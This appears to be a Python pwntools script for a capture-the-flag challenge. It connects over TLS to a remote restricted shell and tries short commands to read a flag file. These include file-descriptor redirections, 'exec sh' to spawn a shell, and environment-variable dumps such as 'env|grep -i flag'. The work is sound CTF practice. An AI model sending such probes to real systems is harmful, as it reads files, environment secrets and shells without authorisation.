#!/usr/bin/env python3
from pwn import *
import ssl
import socket
import time

context.log_level = 'warn'

HOST = '58fbf0ab4786d7a6.chal.ctf.ae'
PORT = 443

def try_cmd_extended(cmd, wait_time=3):
    print(f"\n[*] Command: {repr(cmd)} ({len(cmd)} bytes)")
    
    context_ssl = ssl.create_default_context()
    context_ssl.check_hostname = False
    context_ssl.verify_mode = ssl.CERT_NONE
    
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(wait_time + 1)
    sock.connect((HOST, PORT))
    
    ssl_sock = context_ssl.wrap_socket(sock, server_hostname=HOST)
    
    welcome = ssl_sock.recv(4096)
    print(f"    Welcome: {welcome[:50]}")
    
    ssl_sock.send(cmd)
    print(f"    Sent command, waiting {wait_time}s...")
    
    time.sleep(wait_time)
    
    all_data = b""
    try:
        sock.setblocking(False)
        while True:
            try:
                data = ssl_sock.recv(4096)
                if not data:
                    break
                all_data += data
                print(f"    [+] Received {len(data)} bytes")
            except:
                break
    except:
        pass
    
    if all_data:
        print(f"    Total: {len(all_data)} bytes")
        if len(all_data) > 100 or b"flag" in all_data.lower() or b"{" in all_data:
            print(f"    [!!!] Interesting response:")
            print(all_data.decode('latin-1', errors='ignore'))
    
    try:
        ssl_sock.close()
    except:
        pass
    
    return all_data

print("="*60)
print("Trying file descriptor redirection")
print("="*60)

# Try to redirect output to the socket (fd might be 3, 4, 5...)
fd_commands = [
    b"cat flag>&1\n",          # Redirect to stdout (11 bytes)
    b"cat flag>&2\n",          # Redirect to stderr (11 bytes)
    b"cat flag>&3\n",          # Redirect to fd 3 (11 bytes)
    b"cat flag>&4\n",          # Redirect to fd 4 (11 bytes)
    b"cat flag 1>&3\n",        # Explicit stdout to fd 3 (13 bytes)
    b"cat flag 2>&1\n",        # Stderr to stdout (13 bytes)
]

for cmd in fd_commands:
    try_cmd_extended(cmd)

print("\n" + "="*60)
print("Trying exec to replace the shell")
print("="*60)

exec_commands = [
    b"exec cat flag\n",        # Replace shell with cat (14 bytes)
    b"exec sh\n",              # Replace with interactive shell (9 bytes)
]

for cmd in exec_commands:
    try_cmd_extended(cmd, wait_time=5)

print("\n" + "="*60)
print("Trying to write output to a specific place")
print("="*60)

write_commands = [
    b"cat flag>&0\n",          # Write to stdin (11 bytes)
    b"cat flag>/dev/tty\n",    # Write to tty (17 bytes)
]

for cmd in write_commands:
    try_cmd_extended(cmd)

print("\n" + "="*60)
print("Maybe the flag is in an environment variable?")
print("="*60)

env_commands = [
    b"echo $0\n",              # Shell name (8 bytes)
    b"echo $PWD\n",            # Current dir (10 bytes)
    b"echo $HOME\n",           # Home dir (11 bytes)
    b"echo $USER\n",           # User (11 bytes)
    b"echo $PATH\n",           # Path (11 bytes)
    b"env|grep -i flag\n",     # Search env for flag (18 bytes)
    b"printenv|grep f\n",      # Search env (17 bytes)
]

for cmd in env_commands:
    if len(cmd) <= 21:
        try_cmd_extended(cmd)

print("\n" + "="*60)
print("What if I need to sleep/wait for async execution?")
print("="*60)

# Send a command and wait longer
try_cmd_extended(b"cat flag\n", wait_time=10)
